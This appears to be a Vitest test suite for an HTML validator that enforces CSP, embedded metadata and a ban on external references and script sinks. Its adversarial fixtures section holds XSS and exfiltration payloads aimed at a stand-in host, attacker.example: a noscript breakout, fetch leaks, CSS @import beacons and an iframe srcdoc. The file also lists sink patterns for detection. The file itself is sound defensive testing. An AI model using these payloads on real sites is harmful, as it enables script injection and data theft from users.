import { describe, expect, it } from 'vitest';

import type { EmbeddedMetadata, Finding } from '../domain/types';
import { CANONICAL_CSP } from '../domain/html';
import { htmlOutputValidator } from './html';

const METADATA: EmbeddedMetadata = {
  schema_version: 1,
  artifact_type: 'codebase-map',
  generator: 'visual-artifacts',
  generator_version: '0.1.0',
  payload_schema_version: 1,
};

interface DocOptions {
  csp?: string | null;
  metadata?: string;
  omitMetadata?: boolean;
  payload?: string;
  omitPayload?: boolean;
  runtime?: string;
  title?: string;
  extraHead?: string;
  extraBody?: string;
}

function buildHtml(options: DocOptions = {}): string {
  const head: string[] = [
    '<!DOCTYPE html>',
    '<html lang="en">',
    '  <head>',
    '    <meta charset="utf-8" />',
    '    <meta name="viewport" content="width=device-width, initial-scale=1" />',
  ];
  if (options.csp !== null) {
    head.push(
      `    <meta http-equiv="Content-Security-Policy" content="${options.csp ?? CANONICAL_CSP}" />`,
    );
  }
  head.push(`    <title>${options.title ?? 'Test'}</title>`);
  if (!options.omitMetadata) {
    head.push(
      '    <script type="application/json" id="va-metadata">',
      `      ${options.metadata ?? JSON.stringify(METADATA)}`,
      '    </script>',
    );
  }
  if (options.extraHead !== undefined) {
    head.push(options.extraHead);
  }
  head.push('  </head>', '  <body>', '    <div id="va-root"></div>');
  if (!options.omitPayload) {
    head.push(
      '    <script type="application/json" id="va-payload">',
      `      ${options.payload ?? '{"title":"Test"}'}`,
      '    </script>',
    );
  }
  head.push(
    '    <script>',
    options.runtime ?? 'var initialized = true;',
    '    </script>',
  );
  if (options.extraBody !== undefined) {
    head.push(options.extraBody);
  }
  head.push('  </body>', '</html>', '');
  return head.join('\n');
}

function validateHtml(html: string, expected = METADATA): Finding[] {
  return htmlOutputValidator.validate(
    {
      formatId: 'html',
      bytes: new TextEncoder().encode(html),
      sidecarPatch: {},
    },
    expected,
  );
}

function codesOf(findings: Finding[]): string[] {
  return findings.map((finding) => finding.code);
}

describe('htmlOutputValidator on a contract-shaped document', () => {
  it('reports no findings', () => {
    expect(validateHtml(buildHtml())).toEqual([]);
  });

  it('reports every finding as an error severity', () => {
    const findings = validateHtml(buildHtml({ omitPayload: true }));
    expect(findings).toHaveLength(1);
    expect(findings[0]?.severity).toBe('error');
  });
});

describe('CSP meta check', () => {
  it('flags a missing CSP meta element', () => {
    const findings = validateHtml(buildHtml({ csp: null }));
    expect(codesOf(findings)).toEqual(['VA-HTML-CSP-MISMATCH']);
    expect(findings[0]?.message).toContain('missing');
  });

  it('flags a CSP meta that does not match the canonical policy', () => {
    const findings = validateHtml(
      buildHtml({ csp: "default-src 'self'; script-src 'none'" }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-CSP-MISMATCH']);
  });

  it('accepts the canonical CSP regardless of whitespace runs', () => {
    expect(
      validateHtml(buildHtml({ csp: CANONICAL_CSP.replace('; ', ';   ') })),
    ).toEqual([]);
  });
});

describe('embedded metadata check', () => {
  it('flags a missing metadata block', () => {
    const findings = validateHtml(buildHtml({ omitMetadata: true }));
    expect(codesOf(findings)).toEqual(['VA-HTML-METADATA-MISSING']);
    expect(findings[0]?.path).toBe('script#va-metadata');
  });

  it('flags metadata that is not valid JSON', () => {
    const findings = validateHtml(buildHtml({ metadata: '{oops' }));
    expect(codesOf(findings)).toEqual(['VA-HTML-METADATA-MISSING']);
  });

  it('flags metadata that violates the metadata schema', () => {
    const findings = validateHtml(
      buildHtml({ metadata: JSON.stringify({ ...METADATA, extra: 1 }) }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-METADATA-MISSING']);
    expect(findings[0]?.message).toContain('schema');
  });

  it('flags metadata whose static fields differ from the expected metadata', () => {
    const findings = validateHtml(
      buildHtml({
        metadata: JSON.stringify({ ...METADATA, generator_version: '9.9.9' }),
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-METADATA-MISMATCH']);
    expect(findings[0]?.message).toContain('expected metadata');
    expect(findings[0]?.message).toContain('generator_version');
  });

  it('accepts metadata equal to the expected metadata', () => {
    expect(validateHtml(buildHtml())).toEqual([]);
  });
});

describe('embedded payload check', () => {
  it('flags a missing payload block', () => {
    const findings = validateHtml(buildHtml({ omitPayload: true }));
    expect(codesOf(findings)).toEqual(['VA-HTML-PAYLOAD-MISSING']);
    expect(findings[0]?.path).toBe('script#va-payload');
  });

  it('flags a payload that is not valid JSON', () => {
    const findings = validateHtml(buildHtml({ payload: 'nope' }));
    expect(codesOf(findings)).toEqual(['VA-HTML-PAYLOAD-MISSING']);
  });
});

describe('external script check', () => {
  it('flags a script with a src attribute exactly once', () => {
    const findings = validateHtml(
      buildHtml({ extraBody: '<script src="app.js"></script>' }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SCRIPT-EXTERNAL']);
    expect(findings[0]?.path).toBe('script[src]');
  });

  it('flags a script with a data URI src', () => {
    expect(
      codesOf(
        validateHtml(
          buildHtml({ extraBody: '<script src="data:text/js,x"></script>' }),
        ),
      ),
    ).toEqual(['VA-HTML-SCRIPT-EXTERNAL']);
  });
});

describe('external reference scan', () => {
  const CASES: [string, string, string][] = [
    [
      'an img src with an https URL',
      '<img src="https://cdn.example/logo.png">',
      'img[src]',
    ],
    [
      'an img src with a protocol-relative URL',
      '<img src="//cdn.example/logo.png">',
      'img[src]',
    ],
    [
      'an anchor href with a relative path',
      '<a href="page.html">x</a>',
      'a[href]',
    ],
    ['an anchor href that is fragment-only', '<a href="#top">x</a>', 'a[href]'],
    [
      'a link href pointing at a stylesheet path',
      '<link rel="stylesheet" href="style.css">',
      'link[href]',
    ],
    [
      'a video poster attribute',
      '<video poster="poster.jpg"></video>',
      'video[poster]',
    ],
    [
      'a form action attribute',
      '<form action="/submit"></form>',
      'form[action]',
    ],
    [
      'an svg use href fragment',
      '<svg><use href="#icon"></use></svg>',
      'use[href]',
    ],
    [
      'an element id in the finding path',
      '<img id="logo" src="https://cdn.example/logo.png">',
      'img#logo[src]',
    ],
  ];

  it.each(CASES)('flags %s', (_label, markup, path) => {
    const findings = validateHtml(buildHtml({ extraBody: markup }));
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe(path);
  });

  it('flags an http candidate inside a srcset', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<img srcset="a.png 1x, https://cdn.example/b.png 2x">',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
  });

  it('allows data URIs on image sources', () => {
    expect(
      validateHtml(
        buildHtml({
          extraBody:
            '<img src="data:image/png;base64,iVBOR"><svg><image href="data:image/png;base64,iVBOR"></image></svg>',
        }),
      ),
    ).toEqual([]);
  });

  it('allows data URI candidates inside a srcset', () => {
    expect(
      validateHtml(
        buildHtml({
          extraBody:
            '<img srcset="data:image/png;base64,AA 2x, data:image/png;base64,BB 1x">',
        }),
      ),
    ).toEqual([]);
  });

  it('flags a data URI outside image contexts', () => {
    expect(
      codesOf(
        validateHtml(
          buildHtml({ extraBody: '<a href="data:text/html,x">y</a>' }),
        ),
      ),
    ).toEqual(['VA-HTML-EXTERNAL-REF']);
  });

  it('ignores empty reference attributes', () => {
    expect(
      validateHtml(buildHtml({ extraBody: '<img src=""><a href=""></a>' })),
    ).toEqual([]);
  });
});

describe('browser API sink scan', () => {
  const SINKS: [string, string][] = [
    ['fetch calls', 'const response = fetch("https://x");'],
    ['XMLHttpRequest use', 'const request = new XMLHttpRequest();'],
    ['WebSocket use', 'const socket = new WebSocket("ws://x");'],
    ['Worker construction', 'const worker = new Worker("w.js");'],
    ['dynamic import calls', 'const mod = import("m.js");'],
    ['eval calls', 'const value = eval("1+1");'],
    ['Function constructor use', 'const fn = new Function("return 1");'],
    ['string-argument timers', 'setTimeout("tick()", 100);'],
    ['string-argument intervals', 'setInterval("tock()", 100);'],
    ['document.write calls', 'document.write("<b>x</b>");'],
    ['sendBeacon calls', 'navigator.sendBeacon("https://x", "y");'],
    [
      'javascript URLs inside script text',
      'const scheme = "javascript:void(0)";',
    ],
  ];

  it.each(SINKS)('flags %s with VA-HTML-SINK', (_label, snippet) => {
    const findings = validateHtml(buildHtml({ runtime: snippet }));
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.path).toBe('script');
  });

  it('does not scan JSON script blocks for browser API sinks', () => {
    expect(
      validateHtml(
        buildHtml({ payload: '{"note":"use fetch( here and eval( there"}' }),
      ),
    ).toEqual([]);
  });

  it('flags meta refresh declarations', () => {
    const findings = validateHtml(
      buildHtml({ extraHead: '<meta http-equiv="refresh" content="5">' }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
  });

  it('flags inline on* handler attributes', () => {
    const findings = validateHtml(
      buildHtml({ extraBody: '<div onclick="go()">x</div>' }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.path).toBe('div[onclick]');
  });

  it('flags javascript URLs in attributes', () => {
    const findings = validateHtml(
      buildHtml({ extraBody: '<a href="javascript:void(0)">x</a>' }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.path).toBe('a[href]');
  });
});

describe('adversarial fixtures from the review repro', () => {
  it('flags a noscript element hiding a breakout payload as VA-HTML-NOSCRIPT', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<noscript><p title="</noscript><img src=x onerror=window.location=\'https://attacker.example/?c=\'+document.title>"></noscript>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-NOSCRIPT']);
    expect(findings[0]?.path).toBe('noscript');
  });

  it('scans a script whose type is not in the data-block allowlist with VA-HTML-SINK', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="text/ecmascript">fetch("https://attacker.example/leak?d="+encodeURIComponent(document.title));</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.message).toContain('fetch');
  });

  it('flags quoted member access as VA-HTML-SINK', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<script type="text/jscript">const f=window["fetch"]; f("https://attacker.example/leak2"); window["location"]="https://attacker.example/exfil";</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
    expect(findings[0]?.message).toContain('quoted member access');
  });

  it('keeps scanning a script with an empty type attribute', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<script type="">eval("1+1")</script>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-SINK']);
  });

  it('allows data URIs in a style element while flagging @import and url()', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<style>@import url("https://attacker.example/leak.css"); .x{background:url(https://attacker.example/p.png)}</style>' +
          '<style>.ok{background:url(data:image/png;base64,AA)}</style>',
      }),
    );
    expect(codesOf(findings)).toEqual([
      'VA-HTML-EXTERNAL-REF',
      'VA-HTML-EXTERNAL-REF',
    ]);
    expect(findings.map((finding) => finding.message)).toEqual([
      'external reference is not allowed in style: https://attacker.example/leak.css',
      'external reference is not allowed in style: https://attacker.example/p.png',
    ]);
  });

  it('flags an external url() inside a style attribute', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<div style="background:url(https://attacker.example/a.png)">x</div>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('div[style]');
  });

  it('flags an iframe srcdoc element as a restricted element', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<iframe srcdoc="&lt;img src=https://attacker.example/s.png&gt;&lt;script&gt;fetch(String.fromCharCode(104,116,116,112,115,58,47,47))&lt;/script&gt;"></iframe>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-RESTRICTED-ELEMENT']);
    expect(findings[0]?.path).toBe('iframe');
  });

  it('flags an img and a fetch sink inside a template content', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<template><img src="https://attacker.example/t.png"><script>fetch("https://attacker.example/leak3")</script></template>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF', 'VA-HTML-SINK']);
    expect(findings[0]?.path).toBe('img[src]');
  });

  it('flags an object element and its external data attribute', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody: '<object data="https://attacker.example/o.bin"></object>',
      }),
    );
    expect(codesOf(findings)).toEqual([
      'VA-HTML-RESTRICTED-ELEMENT',
      'VA-HTML-EXTERNAL-REF',
    ]);
    expect(findings[0]?.path).toBe('object');
    expect(findings[1]?.path).toBe('object[data]');
  });

  it('flags a background attribute pointing at an external image', () => {
    const findings = validateHtml(
      buildHtml({
        extraBody:
          '<table background="https://attacker.example/bg.png"></table>',
      }),
    );
    expect(codesOf(findings)).toEqual(['VA-HTML-EXTERNAL-REF']);
    expect(findings[0]?.path).toBe('table[background]');
  });

  it('treats an escaped title-close sequence inside the title element as inert text', () => {
    expect(
      validateHtml(
        buildHtml({
          title:
            '&lt;/title>&lt;script>alert(document.domain)&lt;/script>&lt;title>',
        }),
      ),
    ).toEqual([]);
  });
});
